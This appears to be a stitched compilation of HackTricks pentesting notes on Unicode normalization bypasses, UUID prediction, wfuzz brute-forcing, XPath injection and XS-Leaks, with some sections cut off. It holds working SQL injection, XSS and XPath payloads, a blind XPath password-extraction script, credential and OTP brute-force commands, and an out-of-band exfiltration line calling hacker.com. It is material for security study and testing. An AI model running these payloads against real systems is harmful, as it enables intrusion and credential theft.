If an application filters classic ASCII XSS but accepts Unicode lookalikes, SQL Server can convert them into a valid payload **after insertion**:

```sql
CREATE TABLE worstfitx ( vary VARCHAR(50) COLLATE French_CI_AS ); INSERT INTO worstfitx VALUES (N'〈script〉alert(ʹxʹ)〈/script〉'); SELECT vary FROM worstfitx; -- <script>alert('x')</script>
```

This is especially interesting when the app: - validates only before insert - stores the payload in MSSQL - later renders the **stored** value into HTML

> Source: HackTricks

---

## `?` fallback reconstruction

When no Best Fit mapping exists, many Windows code pages fall back to `?`. This can reconstruct blocked syntax:

```sql
INSERT INTO worstfitx VALUES (N'<ʭphp'); SELECT vary FROM worstfitx; -- <?php
```

Useful when `?` is blocked before storage but the DB later creates it.

> Source: HackTricks

---

## Unicode normalization

Unicode normalization occurs when **Unicode characters are normalized to ASCII characters** or to another compatible representation. One common scenario is when the system **modifies** the user input **after checking it**. For example, in some languages a simple call to make the **input uppercase or lowercase** could normalize the given input and the **Unicode will be transformed into ASCII** generating new characters. For more info check:

> Source: HackTricks

---

## `\u` to `%`

Unicode characters are usually represented with the **`\u` prefix**. For example the char `㱋` is `\u3c4b` ([check it here](https://unicode-explorer.com/c/3c4B)). If a backend **transforms** the prefix **`\u` into `%`**, the resulting string will be `%3c4b`, which URL decoded is **`<4b`**. As you can see, a **`<` char is injected**. You could use this technique to **inject any kind of char** if the backend is vulnerable. Check [https://unicode-explorer.com/](https://unicode-explorer.com/) to find the chars you need. This vuln actually comes from a vulnerability a researcher found. For a more in-depth explanation check [https://www.youtube.com/watch?v=aUsAHb0E7Cg](https://www.youtube.com/watch?v=aUsAHb0E7Cg)

> Source: HackTricks

---

## **SQL Injection filter bypass**

Imagine a web page that is using the character `'` to create SQL queries with the user input. This web, as a security measure, **deletes** all occurrences of the character **`'`** from the user input, but **after that deletion** and **before the creation** of the query, it **normalises** using **Unicode** the input of the user. Then, a malicious user could insert a different Unicode character equivalent to `' (0x27)` like `%ef%bc%87` , when the input gets normalised, a single quote is created and a **SQLInjection vulnerability** appears: .png>) **Some interesting Unicode characters** - `o` -- %e1%b4%bc - `r` -- %e1%b4%bf - `1` -- %c2%b9 - `=` -- %e2%81%bc - `/` -- %ef%bc%8f - `-`-- %ef%b9%a3 - `#`-- %ef%b9%9f - `*`-- %ef%b9%a1 - `'` -- %ef%bc%87 - `"` -- %ef%bc%82 - `|` -- %ef%bd%9c

```
' or 1=1-- - %ef%bc%87+%e1%b4%bc%e1%b4%bf+%c2%b9%e2%81%bc%c2%b9%ef%b9%a3%ef%b9%a3+%ef%b9%a3 " or 1=1-- - %ef%bc%82+%e1%b4%bc%e1%b4%bf+%c2%b9%e2%81%bc%c2%b9%ef%b9%a3%ef%b9%a3+%ef%b9%a3 ' || 1==1// %ef%bc%87+%ef%bd%9c%ef%bd%9c+%c2%b9%e2%81%bc%e2%81%bc%c2%b9%ef%bc%8f%ef%bc%8f " || 1==1// %ef%bc%82+%ef%bd%9c%ef%bd%9c+%c2%b9%e2%81%bc%e2%81%bc%c2%b9%ef%bc%8f%ef%bc%8f
```

> Source: HackTricks

---

## Best-Fit / WorstFit translations on Windows

This is **not** standard Unicode normalization, but the exploitation pattern is identical: a security control sees a **safe Unicode character**, and a later Unicode-to-ANSI conversion turns it into dangerous ASCII. On Windows, `U+00AD` (**soft hyphen**) can become `-` on code pages such as **932 / 936 / 950**, which recently led to practical **argument injection** and can also affect **path traversal**, **argument splitting**, and **environment-variable confusion** when ANSI APIs are reached later. Practical probes: - Prefix option-like inputs with `%AD` and look for `-` in logs, error messages or downstream process arguments - Re-test Windows-backed sinks that eventually hit CLI wrappers, archive extractors, CGI binaries or narrow-char filesystem APIs - Combine `%AD` with other compatibility characters such as fullwidth slash `%EF%BC%8F` when the sink reaches path handling

> Source: HackTricks

---

## Cookie / prefix confusion with Unicode whitespace

The same bug class also appears in **cookie parsing**: the browser stores/sends one cookie name, but the server later **trims or normalizes** it before applying security rules. If you can inject cookies from a subdomain, response splitting, or XSS, try **leading Unicode whitespace** before `__Host-` / `__Secure-` names and check whether the backend strips it before parsing or validation.

```javascript
document.cookie = `${String.fromCodePoint(0x2000)}__Host-session=fixated; Domain=.example.com; Path=/; Secure`; document.cookie = `${String.fromCodePoint(0x00A0)}__Secure-session=fixated; Domain=.example.com; Path=/; Secure`;
```

This is highly implementation-dependent, but recent research showed that some server-side frameworks trim a surprisingly wide range of Unicode whitespace while browsers do not all enforce prefix rules the same way. Treat this as a **parser discrepancy / canonicalization** test whenever cookies are security-critical.

> Source: HackTricks

---

## XSS (Cross Site Scripting)

You could use one of the following characters to trick the webapp and exploit a XSS: (2).png>) Notice that for example the first Unicode character proposed can be sent as: `%e2%89%ae` or as `%u226e` (1) (1).png>)

> Source: HackTricks

---

## Discovering

If you can find inside a webapp a value that is being echoed back, you could try to send **‘KELVIN SIGN’ (U+0212A)** which **normalises to "K"** (you can send it as `%e2%84%aa`). **If a "K" is echoed back**, then, some kind of **Unicode normalisation** is being performed. Another **example**: `%F0%9D%95%83%E2%85%87%F0%9D%99%A4%F0%9D%93%83%E2%85%88%F0%9D%94%B0%F0%9D%94%A5%F0%9D%99%96%F0%9D%93%83` after **unicode** is `Leonishan`. A quick way to locally triage candidate characters before sending them to a target is:

```python
import unicodedata, urllib.parse for c in ["\u212A", "\uFF07", "\uFF02", "\uFF0F", "\uFE64", "\uFE65", "\u00AD"]: print(hex(ord(c)), urllib.parse.quote(c), unicodedata.normalize("NFKC", c))
```

> Source: HackTricks

---

## Key Points on Unicode Encoding

Understanding Unicode encoding is pivotal, especially when dealing with interoperability issues among different systems or languages. Here are the main points: - **Code Points and Characters**: In Unicode, each character or symbol is assigned a numerical value known as a "code point". - **Bytes Representation**: The code point (or character) is represented by one or more bytes in memory. For instance, LATIN-1 characters (common in English-speaking countries) are represented using one byte. However, languages with a larger set of characters need more bytes for representation. - **Encoding**: This term refers to how characters are transformed into a series of bytes. UTF-8 is a prevalent encoding standard where ASCII characters are represented using one byte, and up to four bytes for other characters. - **Processing Data**: Systems processing data must be aware of the encoding used to correctly convert the byte stream into characters. - **Variants of UTF**: Besides UTF-8, there are other encoding standards like UTF-16 (using a minimum of 2 bytes, up to 4) and UTF-32 (using 4 bytes for all characters). It's crucial to comprehend these concepts to effectively handle and mitigate …

> Source: HackTricks

---

## Basic Information

Universally Unique Identifiers (UUIDs) are **128-bit numbers used to uniquely identify information** in computer systems. UUIDs are essential in applications where unique identifiers are necessary without central coordination. They are commonly used as database keys and can refer to various elements like documents and sessions. UUIDs are designed primarily for uniqueness, **not secrecy or authorization**. Some versions are predictable, and even a random UUID must not replace an access-control check. The conventional text form contains 32 hexadecimal digits in five groups. - **UUID v1** is time-based, incorporating a timestamp, clock sequence, and node value; implementations may use a MAC address and expose system information. - **UUID v2** is a DCE Security variant derived from v1 and is not specified by current RFC 9562. - **UUID v3 and v5** generate UUIDs using hash values from namespace and name, with v3 using MD5 and v5 using SHA-1. - **UUID v4** carries 122 random bits when produced by a conforming cryptographically secure generator. Guessing risk depends on generator quality and token lifetime, not only the nominal format. > [!TIP] > The version and **variant** occupy fixed …

> Source: HackTricks

---

## Sandwich attack

The "Sandwich Attack" is a specific type of attack that **exploits the predictability of UUID v1 generation in web applications**, particularly in features like password resets. UUID v1 is generated based on time, clock sequence, and the node's MAC address, which can make it somewhat predictable if an attacker can obtain some of these UUIDs generated close in time.

> Source: HackTricks

---

## Sandwich attack — Tools

- The `sandwich` tool automates candidate generation between two observed UUIDv1 values. - Burp Suite's UUID Detector extension identifies UUIDs and highlights their version/variant during proxy analysis.

> Source: HackTricks

---

## Web Tool - WFuzz

A tool to FUZZ web applications anywhere. > [Wfuzz](https://github.com/xmendez/wfuzz) has been created to facilitate the task in web applications assessments and it is based on a simple concept: it replaces any reference to the FUZZ keyword by the value of a given payload.

> Source: HackTricks

---

## **Cookie, filter code (show), proxy**

```bash
wfuzz -c -w users.txt -p 127.0.0.1:8080:HTTP --ss "Welcome " -H "Cookie:id=1312321&user=FUZZ" "http://example.com/index.php"
```

> Source: HackTricks

---

## **Host + explicit IP (reverse proxy / misrouting checks)**

```bash
wfuzz -c -w vhosts.txt --ip 10.10.10.10 \ --hc BBB -H 'Host: FUZZ.example.com' http://example.com/
```

For more methodology around wildcard vhosts and related recon edge-cases, check [this page](../generic-methodologies-and-resources/external-recon-methodology/README.md).

> Source: HackTricks

---

## **Host**

```bash
wfuzz -c -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-20000.txt \ --hc 400,404,403 -H 'Host: FUZZ.example.com' -u http://example.com -t 100
```

> Source: HackTricks

---

## **User-Agent, filter code (hide), proxy**

```bash
wfuzz -c -w user-agents.txt -p 127.0.0.1:8080:HTTP --ss "Welcome " -H "User-Agent: FUZZ" "http://example.com/index.php"
```

> Source: HackTricks

---

## Directory & Files Bruteforce

```bash
# Filter by whitelisting codes wfuzz -c -z file,/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --sc 200,202,204,301,302,307,403 http://example.com/uploads/FUZZ
```

> Source: HackTricks

---

## Fuzz all parameters automatically

```bash
# Bruteforce every GET parameter value without placing FUZZ manually wfuzz -c -z file,/usr/share/seclists/Fuzzing/LFI/LFI-Jhaddix.txt \ -V allvars --hc 404 'http://example.com/index.php?file=1&page=2&lang=en' # Same idea for POST bodies wfuzz -c -z list,"1'-2'-3'" -V allpost \ -d 'username=admin&password=test&otp=000000' \ --ss 'SQL|syntax|warning' http://example.com/login
```

> Source: HackTricks

---

## **Basic, 2 lists, filter string (show), proxy**

```bash
wfuzz -c -w users.txt -w pass.txt -p 127.0.0.1:8080:HTTP --ss "Welcome" --basic FUZZ:FUZ2Z "http://example.com/index.php"
```

> Source: HackTricks

---

## **NTLM, 2 lists, filter string (show), proxy**

```bash
wfuzz -c -w users.txt -w pass.txt -p 127.0.0.1:8080:HTTP --ss "Welcome" --ntlm 'domain\FUZZ:FUZ2Z' "http://example.com/index.php"
```

> Source: HackTricks

---

## **GET, 2 lists, filter string (show), proxy, cookies**

```bash
wfuzz -c -w users.txt -w pass.txt --ss "Welcome " -p 127.0.0.1:8080:HTTP -b "PHPSESSIONID=1234567890abcdef;customcookie=hey" "http://example.com/index.php?username=FUZZ&password=FUZ2Z&action=sign+in"
```

> Source: HackTricks

---

## **JSON API login / OTP bruteforce**

```bash
wfuzz -c -z range,000000-999999 --hh BBB \ -H 'Content-Type: application/json' \ -d '{"username":"admin","otp":"FUZZ"}' \ http://example.com/api/verify
```

> Source: HackTricks

---

## **POST, 2 lists, filter code (show)**

```bash
wfuzz.py -c -z file,users.txt -z file,pass.txt --sc 200 -d "name=FUZZ&password=FUZ2Z&autologin=1&enter=Sign+in" http://zipper.htb/zabbix/index.php # Here we have filtered by code
```

> Source: HackTricks

---

## **POST, 2 paired lists (`zip` iterator)**

```bash
wfuzz -c -w users.txt -w passwords.txt -m zip --sc 200 \ -d 'username=FUZZ&password=FUZ2Z' http://example.com/login
```

> Source: HackTricks

---

## **POST, Single list, filter string (hide)**

```bash
wfuzz -c -w users.txt --hs "Login name" -d "name=FUZZ&password=FUZZ&autologin=1&enter=Sign+in" http://zipper.htb/zabbix/index.php # Here we have filtered by regex in the response body
```

> Source: HackTricks

---

## Recursive discovery

```bash
# Reuse the same payload inside discovered directories up to depth 2 wfuzz -c -w /usr/share/seclists/Discovery/Web-Content/common.txt \ -R 2 --sc 200,301,302,307,403 http://example.com/FUZZ
```

> Source: HackTricks

---

## Save / restore long fuzzing sessions

```bash
wfuzz -c -w dirs.txt --hc 404 --dump-recipe /tmp/wfuzz.recipe http://example.com/FUZZ wfuzz --recipe /tmp/wfuzz.recipe -b 'session=abc123'
```

> Source: HackTricks

---

## Filtering options

```bash
--hs/ss "regex" # Hide/Show by regex in response body # Simple example, match a string: "Invalid username" # Regex example: "Invalid .*" --hc/sc CODE # Hide/Show by code in response --hl/sl NUM # Hide/Show by number of lines in response --hw/sw NUM # Hide/Show by number of words in response --hh/sh NUM # Hide/Show by number of chars in response --filter "c=200 and h!=BBB" # Expression filter (check: wfuzz --filter-help) # c,l,w,h are response code, lines, words and chars # BBB means: use the baseline response value
```

> Source: HackTricks

---

## Baseline filtering (`BBB`)

Very useful when the application answers every invalid request with the **same** `200`, `302` or custom error page.

```bash
# Baseline the response using a value that should not exist wfuzz -c -w /usr/share/seclists/Discovery/Web-Content/common.txt \ --hc BBB http://target.tld/FUZZ{this-should-not-exist-123} # Same idea, but keeping only responses that differ from the baseline in size wfuzz -c -w users.txt -d 'username=FUZZ&password=invalid' \ --filter 'c=200 and h!=BBB' http://target.tld/login.php
```

> Source: HackTricks

---

## Installation

Installed in Kali:

```bash
sudo apt install wfuzz pip install -U wfuzz # Docker image # docker run -v $(pwd)/wordlist:/wordlist/ -it ghcr.io/xmendez/wfuzz wfuzz
```

Github: [https://github.com/xmendez/wfuzz](https://github.com/xmendez/wfuzz) > If `pip install wfuzz` breaks in recent Python environments, upgrade to the latest upstream release first (`pip install -U wfuzz`).

> Source: HackTricks

---

## Output options

```bash
wfuzz -e printers # Prints the available output formats -f /tmp/output.csv,csv # Saves the output in csv format -f /tmp/output.json,json # Saves the output in json format -o json # Prints json to stdout --efield r # Print extra fields (useful to inspect raw request) --field url # Replace default payload column with a selected field
```

> Source: HackTricks

---

## Useful advanced switches

```bash
-R 1 # Recursive path discovery depth -L # Follow HTTP redirections -Z # Scan mode: don't abort on connection/DNS errors (errors become XXX) -m zip # Pair payloads 1:1 instead of using the default cartesian product -m chain # Use one payload after another -V allvars # Fuzz all GET params without placing FUZZ in the URL -V allpost # Fuzz all POST params without placing FUZZ in the body --dump-recipe /tmp/wfuzz.rcp # Save a run for later reuse --recipe /tmp/wfuzz.rcp # Re-run a saved recipe --ip 10.10.10.10 # Connect to a chosen IP while keeping the URL host
```

> Source: HackTricks

---

## Encoders options

```bash
wfuzz -e encoders # Prints the available encoders # Examples: urlencode, md5, base64, hexlify, uri_hex, double urlencode
```

In order to use an encoder, you have to indicate it in the **`-w`** or **`-z`** option. Examples:

```bash
-z file,/path/to/file,md5 # Will use a list inside the file, and will transform each value into its md5 hash before sending it -w /path/to/file,base64 # Will use a list, and transform to base64 -z list,each-element-here,hexlify # Inline list and to hex before sending values
```

You can also **chain** encoders and **combine payloads**:

```bash
# Apply several encoders to the same payload source wfuzz -z list,1-2-3,sha1-sha1@none http://example.com/FUZZ # Pair usernames and passwords line-by-line instead of trying the full cartesian product wfuzz -w users.txt -w passwords.txt -m zip \ -d 'username=FUZZ&password=FUZ2Z' http://example.com/login
```

> Source: HackTricks

---

## **Double OR in Username or in password** (is valid with only 1 vulnerable field)

IMPORTANT: Notice that the **"and" is the first operation made**.

```
Bypass with first match (This requests are also valid without spaces) ' or /* or ' ' or "a" or ' ' or 1 or ' ' or true() or ' string(//user[name/text()='' or true() or '' and password/text()='']/account/text()) Select account 'or string-length(name(.))<10 or' #Select account with length(name)<10 'or contains(name,'adm') or' #Select first account having "adm" in the name 'or contains(.,'adm') or' #Select first account having "adm" in the current value 'or position()=2 or' #Select 2º account string(//user[name/text()=''or position()=2 or'' and password/text()='']/account/text()) Select account (name known) admin' or ' admin' or '1'='2 string(//user[name/text()='admin' or '1'='2' and password/text()='']/account/text())
```

> Source: HackTricks

---

## **Example of queries:**

```
string(//user[name/text()='+VAR_USER+' and password/text()='+VAR_PASSWD+']/account/text()) $q = '/usuarios/usuario[cuenta="' . $_POST['user'] . '" and passwd="' . $_POST['passwd'] . '"]';
```

> Source: HackTricks

---

## **OR bypass in user and password (same value in both)**

```
' or '1'='1 " or "1"="1 ' or ''=' " or ""=" string(//user[name/text()='' or '1'='1' and password/text()='' or '1'='1']/account/text()) Select account Select the account using the username and use one of the previous values in the password field
```

> Source: HackTricks

---

## Basic Syntax

An attack technique known as XPath Injection is utilized to take advantage of applications that form XPath (XML Path Language) queries based on user input to query or navigate XML documents.

> Source: HackTricks

---

## Handling of Unknown Nodes

Wildcards are employed for matching unknown nodes: - **\***: Matches any element node. - **@**\*: Matches any attribute node. - **node()**: Matches any node of any kind. Further examples include: - **/bookstore/\***: Selects all the child element nodes of the bookstore element. - **//\***: Selects all elements in the document. - **//title\[@\*]**: Selects all title elements with at least one attribute of any kind.

> Source: HackTricks

---

## Nodes Described

Expressions are used to select various nodes in an XML document. These expressions and their descriptions are summarized below: - **nodename**: All nodes with the name "nodename" are selected. - **/**: Selection is made from the root node. - **//**: Nodes matching the selection from the current node are selected, regardless of their location in the document. - **.**: The current node is selected. - **..**: The parent of the current node is selected. - **@**: Attributes are selected.

> Source: HackTricks

---

## Utilization of Predicates

Predicates are used to refine selections: - **/bookstore/book\[1]**: The first book element child of the bookstore element is selected. A workaround for IE versions 5 to 9, which index the first node as \[0], is setting the SelectionLanguage to XPath through JavaScript. - **/bookstore/book\[last()]**: The last book element child of the bookstore element is selected. - **/bookstore/book\[last()-1]**: The penultimate book element child of the bookstore element is selected. - **/bookstore/book\[position()<3]**: The first two book elements children of the bookstore element are selected. - **//title\[@lang]**: All title elements with a lang attribute are selected. - **//title\[@lang='en']**: All title elements with a "lang" attribute value of "en" are selected. - **/bookstore/book\[price>35.00]**: All book elements of the bookstore with a price greater than 35.00 are selected. - **/bookstore/book\[price>35.00]/title**: All title elements of the book elements of the bookstore with a price greater than 35.00 are selected.

> Source: HackTricks

---

## XPath Examples

Examples of path expressions and their results include: - **bookstore**: All nodes named "bookstore" are selected. - **/bookstore**: The root element bookstore is selected. It's noted that an absolute path to an element is represented by a path starting with a slash (/). - **bookstore/book**: All book elements that are children of bookstore are selected. - **//book**: All book elements in the document are selected, irrespective of their location. - **bookstore//book**: All book elements that are descendants of the bookstore element are selected, no matter their position under the bookstore element. - **//@lang**: All attributes named lang are selected.

> Source: HackTricks

---

## **Get length of a value and extract it by comparisons:**

```bash
' or string-length(//user[position()=1]/child::node()[position()=1])=4 or ''=' #True if length equals 4 ' or substring((//user[position()=1]/child::node()[position()=1]),1,1)="a" or ''=' #True is first equals "a" substring(//user[userid=5]/username,2,1)=codepoints-to-string(INT_ORD_CHAR_HERE) ... and ( if ( $employee/role = 2 ) then error() else 0 )... #When error() is executed it rises an error and never returns a value
```

> Source: HackTricks

---

## **Python Example**

```python
import requests, string flag = "" l = 0 alphabet = string.ascii_letters + string.digits + "{}_()" for i in range(30): r = requests.get("http://example.com?action=user&userid=2 and string-length(password)=" + str(i)) if ("TRUE_COND" in r.text): l = i break print("[+] Password length: " + str(l)) for i in range(1, l + 1): #print("[i] Looking for char number " + str(i)) for al in alphabet: r = requests.get("http://example.com?action=user&userid=2 and substring(password,"+str(i)+",1)="+al) if ("TRUE_COND" in r.text): flag += al print("[+] Flag: " + flag) break
```

> Source: HackTricks

---

## XPATH injection — Example

```xml
<?xml version="1.0" encoding="ISO-8859-1"?> <data> <user> <name>pepe</name> <password>peponcio</password> <account>admin</account> </user> <user> <name>mark</name> <password>m12345</password> <account>regular</account> </user> <user> <name>fino</name> <password>fino2</password> <account>regular</account> </user> </data>
```

> Source: HackTricks

---

## Access the information

```
All names - [pepe, mark, fino] name //name //name/node() //name/child::node() user/name user//name /user/name //user/name All values - [pepe, peponcio, admin, mark, ...] //user/node() //user/child::node() Positions //user[position()=1]/name #pepe //user[last()-1]/name #mark //user[position()=1]/child::node()[position()=2] #peponcio (password) Functions count(//user/node()) #3*3 = 9 (count all values) string-length(//user[position()=1]/child::node()[position()=1]) #Length of "pepe" = 4 substrig(//user[position()=2/child::node()[position()=1],2,1) #Substring of mark: pos=2,length=1 --> "a"
```

> Source: HackTricks

---

## Identify & stealing the schema

```python
and count(/*) = 1 #root and count(/*[1]/*) = 2 #count(root) = 2 (a,c) and count(/*[1]/*[1]/*) = 1 #count(a) = 1 (b) and count(/*[1]/*[1]/*[1]/*) = 0 #count(b) = 0 and count(/*[1]/*[2]/*) = 3 #count(c) = 3 (d,e,f) and count(/*[1]/*[2]/*[1]/*) = 0 #count(d) = 0 and count(/*[1]/*[2]/*[2]/*) = 0 #count(e) = 0 and count(/*[1]/*[2]/*[3]/*) = 1 #count(f) = 1 (g) and count(/*[1]/*[2]/*[3]/[1]*) = 0 #count(g) = 0 #The previous solutions are the representation of a schema like the following # At this stage, we know only the schema, not the tag names <root> <a> </a> <c> <d></d> <e></e> <f> <h></h> </f> </c> </root> and name(/*[1]) = "root" #Confirm the name of the first tag is "root" and substring(name(/*[1]/*[1]),1,1) = "a" #First char of name of tag `<a>` is "a" and string-to-codepoints(substring(name(/*[1]/*[1]/*),1,1)) = 105 # First character of tag `` is code point 105 ("i") (https://codepoints.net/) #Stealing the schema via OOB doc(concat("http://hacker.com/oob/", name(/*[1]/*[1]), name(/*[1]/*[1]/*[1]))) doc-available(concat("http://hacker.com/oob/", name(/*[1]/*[1]), name(/*[1]/*[1]/*[1])))
```

> Source: HackTricks

---

## Basic Information

XS-Search is a method used for **extracting cross-origin information** by leveraging **side channel vulnerabilities**. Key components involved in this attack include: - **Vulnerable Web**: The target website from which information is intended to be extracted. - **Attacker's Web**: The malicious website created by the attacker, which the victim visits, hosting the exploit. - **Inclusion Method**: The technique employed to incorporate the Vulnerable Web into the Attacker's Web (e.g., window.open, iframe, fetch, HTML tag with href, etc.). - **Leak Technique**: Techniques used to discern differences in the state of the Vulnerable Web based on information gathered through the inclusion method. - **States**: The two potential conditions of the Vulnerable Web, which the attacker aims to distinguish. - **Detectable Differences**: Observable variations that the attacker relies on to infer the state of the Vulnerable Web.

> Source: HackTricks

---

## Detectable Differences

Several aspects can be analyzed to differentiate the states of the Vulnerable Web: - **Status Code**: Distinguishing between **various HTTP response status codes** cross-origin, like server errors, client errors, or authentication errors. - **API Usage**: Identifying **usage of Web APIs** across pages, revealing whether a cross-origin page employs a specific JavaScript Web API. - **Redirects**: Detecting navigations to different pages, not just HTTP redirects but also those triggered by JavaScript or HTML. - **Page Content**: Observing **variations in the HTTP response body** or in page sub-resources, such as the **number of embedded frames** or size disparities in images. - **HTTP Header**: Noting the presence or possibly the value of a **specific HTTP response header**, including headers like X-Frame-Options, Content-Disposition, and Cross-Origin-Resource-Policy. - **Timing**: Noticing consistent time disparities between the two states.

> Source: HackTricks

---

## Inclusion Methods

- **HTML Elements**: HTML offers various elements for **cross-origin resource inclusion**, like stylesheets, images, or scripts, compelling the browser to request a non-HTML resource. A compilation of potential HTML elements for this purpose can be found at [https://github.com/cure53/HTTPLeaks](https://github.com/cure53/HTTPLeaks). - **Frames**: Elements such as **iframe**, **object**, and **embed** can embed HTML resources directly into the attacker's page. If the page **lacks framing protection**, JavaScript can access the framed resource’s window object via the contentWindow property. - **Pop-ups**: The **`window.open`** method opens a resource in a new tab or window, providing a **window handle** for JavaScript to interact with methods and properties following the SOP. Pop-ups, often used in single sign-on, circumvent framing and cookie restrictions of a target resource. However, modern browsers restrict pop-up creation to certain user actions. - **JavaScript Requests**: JavaScript permits direct requests to target resources using **XMLHttpRequests** or the **Fetch API**. These methods offer precise control over the request, like opting to follow HTTP redirects.

> Source: HackTricks

---

## Leak Techniques

- **Event Handler**: A classical leak technique in XS-Leaks, where event handlers like **onload** and **onerror** provide insights about resource loading success or failure. - **Error Messages**: JavaScript exceptions or special error pages can provide leak information either directly from the error message or by differentiating between its presence and absence. - **Global Limits**: Physical limitations of a browser, like memory capacity or other enforced browser limits, can signal when a threshold is reached, serving as a leak technique. - **Global State**: Detectable interactions with browsers' **global states** (e.g., the History interface) can be exploited. For instance, the **number of entries** in a browser's history can offer clues about cross-origin pages. - **Performance API**: This API provides **performance details of the current page**, including network timing for the document and loaded resources, enabling inferences about requested resources. - **Readable Attributes**: Some HTML attributes are **readable cross-origin** and can be used as a leak technique. For instance, the `window.frame.length` property allows JavaScript to count the frames included in a webpage …

> Source: HackTricks

---

## **CORP**

- **Inclusion Methods**: Fetch API - **Detectable Difference**: Header - **More info**: [**https://xsleaks.dev/docs/attacks/browser-features/corp/**](https://xsleaks.dev/docs/attacks/browser-features/corp/) - **Summary:** Resources secured with Cross-Origin Resource Policy (CORP) will throw an error when fetched from a disallowed origin. - **Code Example**: [https://xsinator.com/testing.html#CORP%20Leak](https://xsinator.com/testing.html#CORP%20Leak) The CORP header is a relatively new web platform security feature that when set b**locks no-cors cross-origin requests to the given resource**. The presence of the header can be detected, because a resource protected with CORP will **throw an error when fetched**.

> Source: HackTricks

---

## CORS Error

- **Inclusion Methods**: Fetch API - **Detectable Difference**: Header - **More info**: [https://xsinator.com/paper.pdf](https://xsinator.com/paper.pdf) (5.3) - **Summary:** In Security Assertions (SA), CORS error messages inadvertently expose the full URL of redirected requests. - **Code Example**: [https://xsinator.com/testing.html#CORS%20Error%20Leak](https://xsinator.com/testing.html#CORS%20Error%20Leak) This technique enables an attacker to **extract the destination of a cross-origin site's redirect** by exploiting how Webkit-based browsers handle CORS requests. Specifically, when a **CORS-enabled request** is sent to a target site that issues a redirect based on user state and the browser subsequently denies the request, the **full URL of the redirect's target** is disclosed within the error message. This vulnerability not only reveals the fact of the redirect but also exposes the redirect's endpoint and any **sensitive query parameters** it may contain.

> Source: HackTricks

---

## CORS error on Origin Reflection misconfiguration <a href="#cors-error-on-origin-reflection-misconfiguration" id="cors-error-on-origin-reflection-misconfiguration"></a>

- **Inclusion Methods**: Fetch API - **Detectable Difference**: Headers - **More info**: [https://xsleaks.dev/docs/attacks/cache-probing/#cors-error-on-origin-reflection-misconfiguration](https://xsleaks.dev/docs/attacks/cache-probing/#cors-error-on-origin-reflection-misconfiguration) - **Summary**: If the Origin header is reflected in the header `Access-Control-Allow-Origin` it's possible to check if a resource is in the cache already. - **Code Example**: [https://xsleaks.dev/docs/attacks/cache-probing/#cors-error-on-origin-reflection-misconfiguration](https://xsleaks.dev/docs/attacks/cache-probing/#cors-error-on-origin-reflection-misconfiguration) In case the **Origin header** is being **reflected** in the header `Access-Control-Allow-Origin` an attacker can abuse this behaviour to try to **fetch** the **resource** in **CORS** mode. If an **error** **isn't** triggered, it means that it was **correctly retrieved form the web**, if an error is **triggered**, it's because it was **accessed from the cache** (the error appears because the cache saves a response with a CORS header allowing the original domain and not the attackers domain)**.**\ Note that if the origin isn't reflected …

> Source: HackTricks

---

## CSP Directive

- **Inclusion Methods**: Frames - **Detectable Difference**: Header - **More info**: [https://bugs.chromium.org/p/chromium/issues/detail?id=1105875](https://bugs.chromium.org/p/chromium/issues/detail?id=1105875) - **Summary:** CSP header directives can be probed using the CSP iframe attribute, revealing policy details. - **Code Example**: [https://xsinator.com/testing.html#CSP%20Directive%20Leak](https://xsinator.com/testing.html#CSP%20Directive%20Leak) A novel feature in Google Chrome (GC) allows web pages to **propose a Content Security Policy (CSP)** by setting an attribute on an iframe element, with policy directives transmitted along with the HTTP request. Normally, the embedded content must **authorize this via an HTTP header**, or an **error page is displayed**. However, if the iframe is already governed by a CSP and the newly proposed policy isn't more restrictive, the page will load normally. This mechanism opens a pathway for an attacker to **detect specific CSP directives** of a cross-origin page by identifying the error page. Although this vulnerability was marked as fixed, our findings reveal a **new leak technique** capable of detecting the error page, suggesting …

> Source: HackTricks

---

## CSP Violation/Detection

- **Inclusion Methods**: Pop-ups - **Detectable Difference**: Status Code - **More info**: [https://bugs.chromium.org/p/chromium/issues/detail?id=313737](https://bugs.chromium.org/p/chromium/issues/detail?id=313737), [https://lists.w3.org/Archives/Public/public-webappsec/2013May/0022.html](https://lists.w3.org/Archives/Public/public-webappsec/2013May/0022.html), [https://xsleaks.dev/docs/attacks/navigations/#cross-origin-redirects](https://xsleaks.dev/docs/attacks/navigations/#cross-origin-redirects) - **Summary:** Allowing only the victims website in the CSP if we accessed it tries to redirect to a different domain the CSP will trigger a detectable error. - **Code Example**: [https://xsinator.com/testing.html#CSP%20Violation%20Leak](https://xsinator.com/testing.html#CSP%20Violation%20Leak), [https://ctf.zeyu2001.com/2023/hacktm-ctf-qualifiers/secrets#intended-solution-csp-violation](https://ctf.zeyu2001.com/2023/hacktm-ctf-qualifiers/secrets#intended-solution-csp-violation) A XS-Leak can use the CSP to detect if a cross-origin site was redirected to a different origin. This leak can detect the redirect, but additionally, the domain of the redirect target leaks. The basic idea of …

> Source: HackTricks

---

## Cache

- **Inclusion Methods**: Frames, Pop-ups - **Detectable Difference**: Page Content - **More info**: [https://xsleaks.dev/docs/attacks/cache-probing/#cache-probing-with-error-events](https://xsleaks.dev/docs/attacks/cache-probing/#cache-probing-with-error-events), [https://sirdarckcat.blogspot.com/2019/03/http-cache-cross-site-leaks.html](https://sirdarckcat.blogspot.com/2019/03/http-cache-cross-site-leaks.html) - **Summary:** Clear the file from the cache. Opens target page checks if the file is present in the cache. - **Code Example:** Browsers might use one shared cache for all websites. Regardless of their origin, it is possible to deduct whether a target page has **requested a specific file**. If a page loads an image only if the user is logged in, you can **invalidate** the **resource** (so it's no longer cached if it was, see more info links), **perform a request** that could load that resource and try to load the resource **with a bad request** (e.g. using an overlong referer header). If the resource load **didn't trigger any error**, it's because it was **cached**.

> Source: HackTricks

---

## Media Error

